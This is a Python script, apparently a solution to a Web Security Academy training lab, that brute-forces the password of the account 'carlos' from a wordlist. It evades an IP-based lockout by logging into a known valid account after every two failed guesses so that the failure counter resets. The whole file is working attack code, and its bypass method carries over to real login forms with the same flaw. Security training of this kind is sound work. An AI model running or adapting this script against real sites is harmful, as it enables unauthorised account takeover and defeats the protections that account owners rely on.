# python authentication_solution_4.py -t https://0ac60013039ab0b482d7abe900dd005d.web-security-academy.net/ -u carlos -P credentials\passwords.txt --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import time
import sys

class AuthenticationExploit:
    def __init__(self, target_url, username, passwords_wordlist, proxy=None):
        self.url = target_url.rstrip('/')
        self.usernames = username
        self.passwords_wordlist = passwords_wordlist
        
        # Tạo httpx Client với HTTP/2
        self.session = httpx.Client(
            http2=True,           # Bật HTTP/2
            timeout=30,           # Timeout 30s
            verify=False,         # Tắt SSL verify
            proxy=proxy,          # Proxy (1 string)
            follow_redirects=False # Tự động follow redirect
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def open_file(self, path):
        try:
            with open(path, "r") as file:
                return [line.strip() for line in file.readlines()]
        except FileNotFoundError:
            print(f"[-] Không tìm thấy file: {path}")

    def login(self, username, password, headers=None, follow_redirects=False):
        login_url = f"{self.url}/login"

        data = {
            "username": username,
            "password": password,
        }

        res = self.session.post(login_url, data=data, headers=headers, follow_redirects=follow_redirects)
        
        return res

    def brute_force_password_rotation_account(self, valid_username, valid_password, username_target):
        file_passwords = self.open_file(self.passwords_wordlist)
        passwords_found = []

        for i, password in enumerate(file_passwords, start=1):
            brute_force_res = self.login(username=username_target, password=password, follow_redirects=False)

            match = re.findall(r"You\shave\smade\stoo\smany\sincorrect\slogin\sattempts\.\sPlease\stry\sagain\sin\s1\sminute\(s\)\.(?=<\/p>)", brute_force_res.text)
            print(f"[{i}] carlos:{password} → {brute_force_res.status_code} match: {match}")
            
            if brute_force_res.status_code == 302:
                print(f"[+] Found login password {password} account {username_target}")
                passwords_found.append(password)
                break

            # login valid account
            # wiener~peter
            # để reset trước khi đạt ngưỡng counter = 3
            if i % 2 == 0:
                valid_account_res = self.login(username=valid_username, password=valid_password, follow_redirects=False)
                print(f"[!] DEBUG valid username: {valid_username} password: {valid_password}")
                print(f"[!] DEBUG {valid_account_res.status_code}")
                if valid_account_res.status_code == 302:
                    print(f"[*] Found login valid account {valid_username} ~ {valid_password} successful")
            
        return passwords_found

def main():
    parser = argparse.ArgumentParser(description="Lab: Broken brute-force protection, IP block")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Usernames account brute-force")
    parser.add_argument("-P", "--passwords", required=True, help="Password wordlist")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = AuthenticationExploit(args.target, args.username, args.passwords, args.proxy)
    passwords = exploit_bot.brute_force_password_rotation_account(
        valid_username="wiener", 
        valid_password="peter", 
        username_target="carlos"
        )
    
    print(f"[!] DEBUG {passwords}")

    username = "carlos"
    password = passwords[0]

    res = exploit_bot.login(username=username, password=password, follow_redirects=True)
    if 'Log out' in res.text:
        print(f"[*] Solved lab!")

if __name__ == "__main__":
    main()
